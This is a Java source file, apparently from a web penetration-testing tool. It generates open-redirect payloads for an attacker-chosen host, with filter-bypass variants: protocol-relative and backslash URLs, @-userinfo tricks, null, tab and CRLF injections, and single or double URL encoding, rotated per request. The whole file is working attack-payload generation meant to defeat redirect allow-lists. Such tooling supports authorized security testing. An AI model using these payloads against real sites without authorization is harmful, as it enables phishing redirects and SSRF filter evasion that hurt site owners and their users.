package ninja.ssrf.redirect;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;

/**
 * Builds open-redirect style payloads from a hostname (e.g. {@code evil.com}).
 * Includes common patterns from cheat sheets, protocol-relative URLs, slashes, and filter tricks.
 */
public final class OpenRedirectPayloads {

    public static final String BYPASS_NONE = "None";
    public static final String BYPASS_ALL_ROTATE = "All bypasses (rotate per request)";
    public static final String BYPASS_URL_ENCODE = "URL-encode full payload";
    public static final String BYPASS_DOUBLE_SLASH_ENCODED = "Encode slashes as %2f%2f";
    public static final String BYPASS_DOUBLE_ENCODE = "Double-URL-encode payload";
    public static final String BYPASS_MIXED_CASE_SCHEME = "Mixed-case scheme (HtTp://)";
    public static final String BYPASS_TAB_NULL = "Tab / null between scheme and //";

    public static String[] bypassOptions() {
        return new String[] {
                BYPASS_NONE,
                BYPASS_ALL_ROTATE,
                BYPASS_URL_ENCODE,
                BYPASS_DOUBLE_SLASH_ENCODED,
                BYPASS_DOUBLE_ENCODE,
                BYPASS_MIXED_CASE_SCHEME,
                BYPASS_TAB_NULL
        };
    }

    private OpenRedirectPayloads() {}

    /**
     * Strip scheme/path; keep host[:port] for building payloads.
     */
    public static String normalizeHost(String input) {
        if (input == null) {
            return "";
        }
        String s = input.trim();
        if (s.isEmpty()) {
            return "";
        }
        if (s.contains("://")) {
            try {
                java.net.URL u = new java.net.URL(s);
                String h = u.getHost();
                if (h != null && !h.isEmpty()) {
                    int p = u.getPort();
                    return p > 0 ? h + ":" + p : h;
                }
            } catch (Exception ignored) {
                // fall through
            }
        }
        s = s.replaceFirst("^/+", "");
        int slash = s.indexOf('/');
        if (slash > 0) {
            s = s.substring(0, slash);
        }
        int q = s.indexOf('?');
        if (q > 0) {
            s = s.substring(0, q);
        }
        return s.trim();
    }

    /**
     * Base payloads (no extra encoding pass). Caller may add encoding variants.
     */
    public static List<String> basePayloads(String host) {
        String h = normalizeHost(host);
        List<String> out = new ArrayList<>();
        if (h.isEmpty()) {
            return out;
        }

        out.add("https://" + h);
        out.add("http://" + h);
        out.add("//" + h);
        out.add("///" + h);
        out.add("////" + h);
        out.add("//" + h + "/");
        out.add("https://" + h + "/");
        out.add("http://" + h + "/");
        out.add(h);
        out.add("https:" + h);
        out.add("http:" + h);
        out.add("https:/" + h);
        out.add("http:/" + h);
        out.add("\\/\\/" + h);
        out.add("/\\/" + h);
        out.add("//" + h + "%2f");
        out.add("//" + h + "%00");
        out.add("https://" + h + "?q=1");
        out.add("//" + h + "?next=/");
        out.add("https://" + h + "#");
        out.add("https://" + h + "%23");
        out.add("//" + h + "@");
        out.add("https://@" + h);
        out.add("https://" + h + ".");
        out.add("https://" + h + "%2e");
        out.add("https://trusted." + h);
        out.add("https://" + h + "/..");
        out.add("https://" + h + "/%2e%2e/");
        out.add("https://" + h + "%2f%2e%2e%2f");
        out.add("https:%2f%2f" + h);
        out.add("https://%2f%2f" + h);
        out.add("//" + h + "%00.example.com");
        out.add("////" + h + "//");
        out.add("https://" + h + "%09");
        out.add("https://" + h + "%0d%0a");
        out.add("/%09//" + h);
        out.add("https://" + h + "/%2f");
        out.add("https://" + h + "%252f");
        out.add("//" + h.toUpperCase(Locale.ROOT));
        out.add("HtTp://" + h);
        out.add("hTTps://" + h);
        out.add("https://" + h + "?redirect=https://" + h);
        out.add("//" + h + "\\");
        out.add("https://" + h + "\\@good.com");

        return dedupePreserveOrder(out);
    }

    /**
     * Adds URL-encoding and slash-encoding variants when {@code extraVariants} is true.
     */
    public static List<String> expand(String host, boolean extraVariants) {
        List<String> bases = basePayloads(host);
        if (!extraVariants) {
            return dedupePreserveOrder(bases);
        }
        Set<String> seen = new LinkedHashSet<>();
        List<String> all = new ArrayList<>();
        for (String b : bases) {
            addIfNew(seen, all, b);
            try {
                addIfNew(seen, all, URLEncoder.encode(b, StandardCharsets.UTF_8.name()));
            } catch (Exception ignored) {}
            addIfNew(seen, all, b.replace("//", "%2f%2f"));
            addIfNew(seen, all, b.replace(".", "%2e"));
            try {
                String once = URLEncoder.encode(b, StandardCharsets.UTF_8.name());
                addIfNew(seen, all, URLEncoder.encode(once, StandardCharsets.UTF_8.name()));
            } catch (Exception ignored) {}
        }
        return all;
    }

    /**
     * Apply selected bypass mode to a single payload (for rotation or single-shot).
     */
    public static String applyBypass(String payload, String mode, int rotateIndex) {
        if (payload == null || mode == null || BYPASS_NONE.equals(mode)) {
            return payload;
        }
        if (BYPASS_ALL_ROTATE.equals(mode)) {
            String[] modes = {
                    BYPASS_NONE,
                    BYPASS_URL_ENCODE,
                    BYPASS_DOUBLE_SLASH_ENCODED,
                    BYPASS_DOUBLE_ENCODE,
                    BYPASS_MIXED_CASE_SCHEME,
                    BYPASS_TAB_NULL
            };
            String m = modes[Math.floorMod(rotateIndex, modes.length)];
            return applyBypass(payload, m, 0);
        }
        try {
            switch (mode) {
                case BYPASS_URL_ENCODE:
                    return URLEncoder.encode(payload, StandardCharsets.UTF_8.name());
                case BYPASS_DOUBLE_SLASH_ENCODED:
                    return payload.replace("//", "%2f%2f");
                case BYPASS_DOUBLE_ENCODE:
                    return URLEncoder.encode(
                            URLEncoder.encode(payload, StandardCharsets.UTF_8.name()),
                            StandardCharsets.UTF_8.name());
                case BYPASS_MIXED_CASE_SCHEME:
                    if (payload.regionMatches(true, 0, "https://", 0, 8)) {
                        return "HtTp://" + payload.substring(8);
                    }
                    if (payload.regionMatches(true, 0, "http://", 0, 7)) {
                        return "HtTp://" + payload.substring(7);
                    }
                    return payload;
                case BYPASS_TAB_NULL:
                    if (payload.contains("//")) {
                        return payload.replaceFirst("//", "%09//");
                    }
                    return payload;
                default:
                    return payload;
            }
        } catch (Exception e) {
            return payload;
        }
    }

    private static void addIfNew(Set<String> seen, List<String> all, String s) {
        if (s == null || s.isEmpty()) {
            return;
        }
        if (seen.add(s)) {
            all.add(s);
        }
    }

    private static List<String> dedupePreserveOrder(List<String> in) {
        Set<String> seen = new LinkedHashSet<>();
        List<String> out = new ArrayList<>();
        for (String s : in) {
            addIfNew(seen, out, s);
        }
        return out;
    }
}
